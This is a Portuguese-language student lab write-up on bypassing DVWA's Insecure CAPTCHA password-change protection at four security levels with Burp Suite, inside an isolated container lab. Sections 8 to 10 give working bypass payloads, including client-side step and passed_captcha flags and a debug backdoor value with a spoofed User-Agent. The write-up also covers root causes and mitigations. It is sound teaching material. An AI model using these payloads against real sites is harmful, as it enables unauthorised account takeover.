<a name="insecure-captcha-dvwa"></a>
# Exploração de Insecure CAPTCHA (DVWA) — Low, Medium, High e Impossible, via Burp Suite

**Disciplina:** Segurança da Informação — UFRN/IMD
**Professor:** Ramon Fontes
**Aluno:** Nathan Martes Passos de Oliveira
**Atividade:** Exploitation and Post-Exploitation (Capítulo 6) — DVWA
**Imagem do alvo:** `ramonfontes/xss_attack` (DVWA)
**Imagem do atacante:** `nmpo/seguranca-web:v1` (`ramonfontes/seguranca` + Burp Suite Community já instalado)

---

## Summary

Este documento descreve, de forma reproduzível, a análise da vulnerabilidade
**Insecure CAPTCHA** do DVWA, nos quatro níveis de segurança (**Low**, **Medium**,
**High** e **Impossible**), usando o **Burp Suite** como proxy de interceptação —
tanto para a descoberta dos artefatos da aplicação quanto para a exploração em si
(via **Proxy → HTTP History** e **Repeater**).

A diferença em relação a uma abordagem baseada só em DevTools do navegador é que o
Burp posiciona-se **entre o Firefox e o servidor**, capturando cada requisição e
resposta HTTP por completo — corpo, headers e cookies — num histórico navegável e
reenviável. Isso permite observar diretamente, sem *View Source*:

- o campo oculto `step` já presente na própria página inicial do CAPTCHA (visível
  no corpo da resposta HTTP capturada pelo Burp, antes mesmo de qualquer envio);
- a mensagem de erro específica de cada nível (`"The CAPTCHA was incorrect..."`
  vs `"You have not passed the CAPTCHA."`), que denuncia a existência de uma
  checagem adicional no Medium;
- e, usando o **Repeater**, testar hipóteses de bypass editando diretamente o
  corpo e os headers de uma requisição já capturada, sem reconstruir nada do zero
  em `curl`.

## Disclaimer

Esta atividade deve ser realizada exclusivamente dentro da topologia virtual
isolada (Containernet), contra a imagem Docker intencionalmente vulnerável
fornecida para fins didáticos. As técnicas aqui descritas não devem ser usadas
contra sistemas de terceiros sem autorização explícita — isso poderá configurar
crime de acordo com a legislação vigente (Lei 12.737/2012).

## Table of Contents

---

- [1. A vulnerabilidade Insecure CAPTCHA](#conceito)
- [2. Script de topologia](#topologia)
- [3. Execução do ambiente](#execucao)
- [4. Pré-requisito: habilitar o módulo CAPTCHA](#prerequisito)
- [5. Configuração do Burp Suite como proxy](#burp-setup)
- [6. Acesso inicial ao DVWA (via Burp)](#acesso)
- [7. Descoberta dos artefatos via Burp](#descoberta)
- [8. Exploração — Nível Low](#low)
- [9. Exploração — Nível Medium](#medium)
- [10. Teste — Nível High (backdoor de teste)](#high)
- [11. Teste — Nível Impossible (mitigação completa)](#impossible)
- [12. Comparação entre os níveis](#comparacao)
- [13. Causa raiz e mitigação](#causa-raiz)
- [14. Observação: ausência de token anti-CSRF](#csrf)
- [15. Reprodução independente do DVWA (imagem própria)](#replicacao)

---

<a name="conceito"></a>
## 1. A vulnerabilidade Insecure CAPTCHA

O módulo protege uma **troca de senha** com CAPTCHA (reCAPTCHA do Google). Na
maioria dos níveis, isso é implementado em **duas etapas HTTP independentes**:

1. **Step 1:** o usuário informa a nova senha e resolve o CAPTCHA → o servidor
   valida e, se aceito, devolve um segundo formulário.
2. **Step 2:** o servidor grava a nova senha no banco de dados.

A falha não está no CAPTCHA, e sim em **como o servidor confia que ele foi
resolvido**. Como cada requisição PHP é processada de forma isolada — sem nenhum
estado de "fase atual" guardado no servidor —, a divisão em duas etapas só existe
do ponto de vista do cliente. Em Low e Medium, nada impede que a etapa 2 seja
enviada diretamente, sem nunca ter passado pela etapa 1 (seção 8); em High, o bug
muda de natureza (seção 10); em Impossible, a falha é corrigida de fato (seção 11).

<a name="topologia"></a>
## 2. Script de topologia

```python
#!/usr/bin/python
import os

from containernet.net import Containernet
from containernet.cli import CLI
from containernet.term import makeTerm
from mininet.log import info, setLogLevel


def topology():
    """Create a network."""
    DISPLAY_ID = 0
    net = Containernet(ipBase='10.200.0.0/24')

    os.system('sudo xhost +local:docker')
    os.system('export DISPLAY=:{}'.format(DISPLAY_ID))

    info("*** Creating nodes\n")
    s1 = net.addSwitch('s1', failMode="standalone")

    webserver1 = net.addDocker(
        'webserver',
        dimage="ramonfontes/xss_attack",
        cpu_shares=20,
        volumes=['/tmp/.X11-unix:/tmp/.X11-unix:rw'],
        environment={'DISPLAY': ":{}".format(DISPLAY_ID)},
        mac='00:00:00:00:00:01'
    )

    chuck1 = net.addDocker(
        'chuck',
        dimage="nmpo/seguranca-web:v1",  # ramonfontes/seguranca + Burp Suite Community
        cpu_shares=20,
        volumes=['/tmp/.X11-unix:/tmp/.X11-unix:rw'],
        environment={'DISPLAY': ":{}".format(DISPLAY_ID)},
        mac='00:00:00:00:00:02'
    )

    info("*** Creating Links\n")
    net.addLink(s1, webserver1)
    net.addLink(s1, chuck1)

    info("*** Starting network\n")
    net.build()
    s1.start([])

    webserver1.cmd("echo '10.200.0.1 webserver' > /etc/hosts")
    chuck1.cmd("echo '10.200.0.1 mysite.com' > /etc/hosts")
    makeTerm(webserver1, cmd="bash -c './main.sh'")

    info("*** Running CLI\n")
    CLI(net)

    info("*** Stopping network\n")
    net.stop()


if __name__ == '__main__':
    setLogLevel('info')
    topology()
```

<a name="execucao"></a>
## 3. Execução do ambiente

```bash
docker pull ramonfontes/xss_attack
docker pull nmpo/seguranca-web:v1
sudo mn -c
sudo python3 lab-captcha.py
```

<a name="prerequisito"></a>
## 4. Pré-requisito: habilitar o módulo CAPTCHA

Sem as chaves do reCAPTCHA no config, a página exibe o erro
`reCAPTCHA API key missing from config file` e **não renderiza o formulário** de
troca de senha.

```
containernet> xterm webserver
```

```bash
webserver# nano /var/www/html/config/config.inc.php
```

```php
$_DVWA[ 'recaptcha_public_key' ]  = '6LeIxAcTAAAAAJcZVRqyHh71UMIEGNQ_MXjiZKhI';
$_DVWA[ 'recaptcha_private_key' ] = '6LeIxAcTAAAAAGG-vFI1TnRWxMZNFuojJ4WifJWe';
```

Salve (`Ctrl+O`, Enter, `Ctrl+X`) e recarregue a página do CAPTCHA.

> Observação: o widget visual do reCAPTCHA chega a carregar no Firefox (Chuck tem
> internet), mas a **verificação feita pelo servidor** junto ao Google não se
> completa, porque o container `webserver` está isolado da internet. Essa
> limitação é relevante na seção 9 (Medium) e na seção 11 (Impossible).

<a name="burp-setup"></a>
## 5. Configuração do Burp Suite como proxy

No xterm do Chuck:

```bash
chuck# burp &
```

(atalho já configurado na imagem `nmpo/seguranca-web:v1`, apontando para
`/opt/BurpSuiteCommunity/BurpSuite`)

1. Na tela inicial, escolha **Temporary project** → **Use Burp defaults** → **Start Burp**.
2. Vá até a aba **Proxy → Proxy settings** (ou **Options**, dependendo da versão) e
   confirme que existe um listener ativo em `127.0.0.1:8080` (vem habilitado por
   padrão).

**Configurar o Firefox para usar esse proxy:**

- Firefox → menu (☰) → **Settings** → **Network Settings** → **Settings...**
- Selecione **Manual proxy configuration**
- HTTP Proxy: `127.0.0.1`, Porta: `8080`
- Marque **Also use this proxy for HTTPS** (não é necessário instalar o
  certificado CA do Burp, pois todo o tráfego deste laboratório é HTTP puro, sem
  TLS)
- OK para salvar

Deixe a aba **Proxy → Intercept** do Burp com **Intercept is off** por enquanto —
vamos navegar livremente primeiro e revisar tudo depois pelo **HTTP History**, que
registra passivamente toda a navegação sem pausar cada requisição.

<a name="acesso"></a>
## 6. Acesso inicial ao DVWA (via Burp)

```bash
chuck# firefox http://mysite.com/vulnerabilities/captcha/ &
```

- Login com as credenciais padrão: **admin / password**
- **Create / Reset Database** (se solicitado) e login novamente
- Em **DVWA Security**, selecione o nível desejado (começando em *Low*)

A partir daqui, toda a navegação já está passando pelo Burp. Confira em
**Proxy → HTTP History**: cada requisição feita pelo Firefox (login, troca de
nível, carregamento da página do CAPTCHA) aparece listada, com método, URL,
status e tamanho da resposta.

<a name="descoberta"></a>
## 7. Descoberta dos artefatos via Burp

### 7.1. O parâmetro `step`, visível só de carregar a página

Clique, no **HTTP History**, na requisição `GET /vulnerabilities/captcha/`. No
painel **Response**, aba **Render** ou **Raw**, role até o formulário HTML da
página. Você verá, já na carga inicial — sem nunca ter enviado nada —:

```html
<form action="#" method="POST">
    <input type="hidden" name="step" value="1" />
    ...
</form>
```

Esse é o primeiro artefato: o campo `step` já nasce com valor `1` na própria
página, antes de qualquer submissão. É essa observação (não suposição) que leva à
pergunta natural: "se o `step` é apenas um valor de formulário, o que acontece se
eu enviar `step=2` direto?" — testado na seção 8.

### 7.2. A diferença de comportamento entre Low e Medium

Preencha o formulário (nova senha = `teste`) e clique em **Change**. No
**HTTP History**, clique na requisição **POST** correspondente:

- Aba **Request** → mostra o corpo enviado: `step=1&password_new=teste&password_conf=teste&g-recaptcha-response=...&Change=Change`
- Aba **Response** → mostra o HTML retornado.

Em **Medium**, repita o teste pulando direto para uma requisição com `step=2` (ver
seção 9) sem incluir nenhum campo adicional: a resposta contém literalmente

```
You have not passed the CAPTCHA.
```

Essa mensagem — visível de forma limpa na aba **Response** do Burp — é a pista
que indica a existência de uma checagem adicional específica do Medium, que o
Low não tem (seção 8).

### 7.3. Enviando ao Repeater

Em qualquer requisição do **HTTP History** que você queira manipular, botão
direito → **Send to Repeater** (ou `Ctrl+R`). A partir daí, toda a exploração das
seções 8–11 é feita editando o corpo (e, no caso do High, os headers) diretamente
no Repeater e clicando **Send**, com o **Response** sempre visível ao lado.

### 7.4. Cookies de sessão

Aba **Proxy → HTTP History**, clique em qualquer requisição → aba **Request** →
seção de headers mostra o `Cookie: PHPSESSID=...; security=...`. O Repeater já
reutiliza automaticamente os cookies da sessão ativa do navegador.

<a name="low"></a>
## 8. Exploração — Nível Low

Com uma requisição no Repeater, edite o corpo para:

```
step=2&password_new=hacked&password_conf=hacked&Change=Change
```

Clique **Send**. **Resposta esperada:**

```
Password Changed.
```

A senha foi alterada sem que o CAPTCHA fosse resolvido nenhuma vez — o Low não
revalida nada na etapa 2.

<a name="medium"></a>
## 9. Exploração — Nível Medium

Mude o nível para **Medium** em *DVWA Security*. No Repeater, teste primeiro sem
`passed_captcha`:

```
step=2&password_new=hacked&password_conf=hacked&Change=Change
```

**Resposta:**

```
You have not passed the CAPTCHA.
```

Essa mensagem (seção 7.2) indica a checagem adicional. Adicionando o campo:

```
step=2&password_new=hacked&password_conf=hacked&passed_captcha=true&Change=Change
```

**Resposta esperada:**

```
Password Changed.
```

> Nota sobre o ambiente offline: tentar completar o fluxo legítimo (resolver o
> CAPTCHA de verdade no Firefox) não avança para a etapa 2 neste laboratório,
> porque a verificação server-side depende do container `webserver` acessar o
> Google, e ele está isolado da internet (seção 4). O nome exato do campo
> `passed_captcha` foi confirmado neste caso através do código-fonte real do
> módulo (compartilhado em aula/pelo professor), não apenas inferido — mas o
> **comportamento** que motiva testá-lo (a mensagem de erro da seção 7.2) é, sim,
> uma observação de caixa-preta genuína, feita via Burp.

<a name="high"></a>
## 10. Teste — Nível High (backdoor de teste)

Mude para **High**. Diferente de Low/Medium, não existe mais `step` — é uma única
requisição. No Repeater, teste primeiro repetindo os bypasses anteriores:

```
password_new=hacked&password_conf=hacked&step=2&passed_captcha=true&Change=Change
```

**Resposta:**

```
The CAPTCHA was incorrect. Please try again.
```

Falhou — o High não lê mais `step`/`passed_captcha` do corpo. A causa raiz aqui é
outra: o código contém uma condição de teste automatizado que aceita um valor
fixo de `g-recaptcha-response` **desde que o header `User-Agent` também seja
`reCAPTCHA`**. No Burp, isso é simples de reproduzir porque o Repeater permite
editar os **headers brutos** da requisição, não só o corpo:

1. No Repeater, na aba de requisição bruta (Raw), localize a linha `User-Agent:` e
   altere o valor para `reCAPTCHA`.
2. No corpo, defina:
```
password_new=hacked&password_conf=hacked&g-recaptcha-response=hidd3n_valu3&Change=Change
```
3. **Send.**

**Resposta esperada:**

```
Password Changed.
```

Esse bypass depende de controlar um **header HTTP**, algo que o DevTools do
navegador não deixa editar livremente numa requisição forjada — é justamente onde
o Burp se mostra mais adequado que a abordagem anterior.

<a name="impossible"></a>
## 11. Teste — Nível Impossible (mitigação completa)

Mude para **Impossible**. Repita, no Repeater, as duas tentativas anteriores
(payload do Low/Medium e o backdoor do High, incluindo o header `User-Agent:
reCAPTCHA`).

**Resultado em ambos os casos:** a requisição é rejeitada antes mesmo de chegar
à lógica de senha — porque o Impossible passa a exigir um `user_token`
(anti-CSRF) válido, verificado logo no início do código, além de exigir a senha
atual e não conter o backdoor de teste. Sem reproduzir esse token (gerado e
validado inteiramente do lado do servidor, por sessão), nenhum payload de corpo
ou header isolado é suficiente.

<a name="comparacao"></a>
## 12. Comparação entre os níveis

| Nível | Controle de segurança | Como burlar | Causa raiz |
|---|---|---|---|
| **Low** | CAPTCHA validado só no step 1 | Enviar `step=2` direto | Verificação ausente na ação crítica |
| **Medium** | Campo oculto `passed_captcha` | Adicionar `passed_captcha=true` | Confiança em dado controlado pelo cliente |
| **High** | Sem `step`; revalida CAPTCHA, mas com atalho de teste | `g-recaptcha-response=hidd3n_valu3` + header `User-Agent: reCAPTCHA` | Código de teste/debug esquecido em produção |
| **Impossible** | Token anti-CSRF + senha atual + sem backdoor | Não burlável por este método | Validação server-side correta, em múltiplas camadas |

<a name="causa-raiz"></a>
## 13. Causa raiz e mitigação

### Causa raiz

- **Low/Medium:** a ação sensível é autorizada por um dado (`step`, `passed_captcha`)
  que trafega no corpo da requisição, controlado inteiramente pelo cliente.
- **High:** a lógica central está correta (reconsulta o CAPTCHA a cada chamada),
  mas um atalho deixado para testes automatizados contorna essa validação por
  completo.
- **Impossible:** nenhuma das duas falhas está presente.

### Mitigações

- Validar o CAPTCHA **no servidor, a cada ação sensível** — nunca confiar em
  flags enviadas pelo cliente.
- Armazenar o estado "CAPTCHA resolvido" **na sessão do servidor**.
- Nunca deixar atalhos de teste/debug ativos em build de produção, ou protegê-los
  atrás de uma flag de ambiente (`APP_ENV=testing`) nunca presente fora de CI.
- Exigir a **senha atual** (defesa em profundidade).
- Implementar token anti-CSRF (`user_token`) validado por sessão.

<a name="csrf"></a>
## 14. Observação: ausência de token anti-CSRF

Via **Proxy → HTTP History**, inspecionando as requisições de Low/Medium/High,
não há nenhum header ou campo de corpo equivalente a um `user_token`. Isso só
aparece no Impossible (seção 11). A ausência desse token nos outros três níveis é
uma falha adicional: o formulário de troca de senha fica exposto a CSRF — um
atacante poderia trocar a senha da vítima só induzindo-a a visitar uma página
armadilhada, sem precisar nem do Burp.

| Mecanismo | Protege contra | Presente em qual nível? |
|---|---|---|
| CAPTCHA | Automação / bots | Todos, mas burlável em Low/Medium/High |
| Token anti-CSRF | Requisição forjada via sessão da vítima | Só no Impossible |

<a name="replicacao"></a>
## 15. Reprodução independente do DVWA (imagem própria)

Para isolar o **padrão arquitetural** da falha (Low/Medium) sem depender do
DVWA nem de internet, foi construída a imagem `nmpo/vulnerable-insecure-captcha:v1`,
com uma aplicação PHP mínima reproduzindo o mesmo bug — também testável via Burp
Repeater, apontando para `http://webserver/index.php` em vez do DVWA:

```
step=2&passed_captcha=true&new_password=hacked
```

(Código completo da aplicação e Dockerfile já entregues anteriormente — ver
`captcha-demo/index.php` e `captcha-demo/Dockerfile`.)

## Referências

- DVWA — Damn Vulnerable Web Application: https://github.com/digininja/DVWA
- OWASP — Testing for CAPTCHA (OWASP-AT-012)
- OWASP — Cross-Site Request Forgery (CSRF)
- OWASP — Broken Access Control / Client-Side Enforcement of Server-Side Security (CWE-602)
- CWE-489 — Active Debug Code
- PortSwigger — Burp Suite Community Edition
- Capítulo 6 — *Exploitation and Post-Exploitation* (material da disciplina)
- Imagens Docker: `ramonfontes/xss_attack`, `nmpo/seguranca-web:v1`, `nmpo/vulnerable-insecure-captcha:v1`
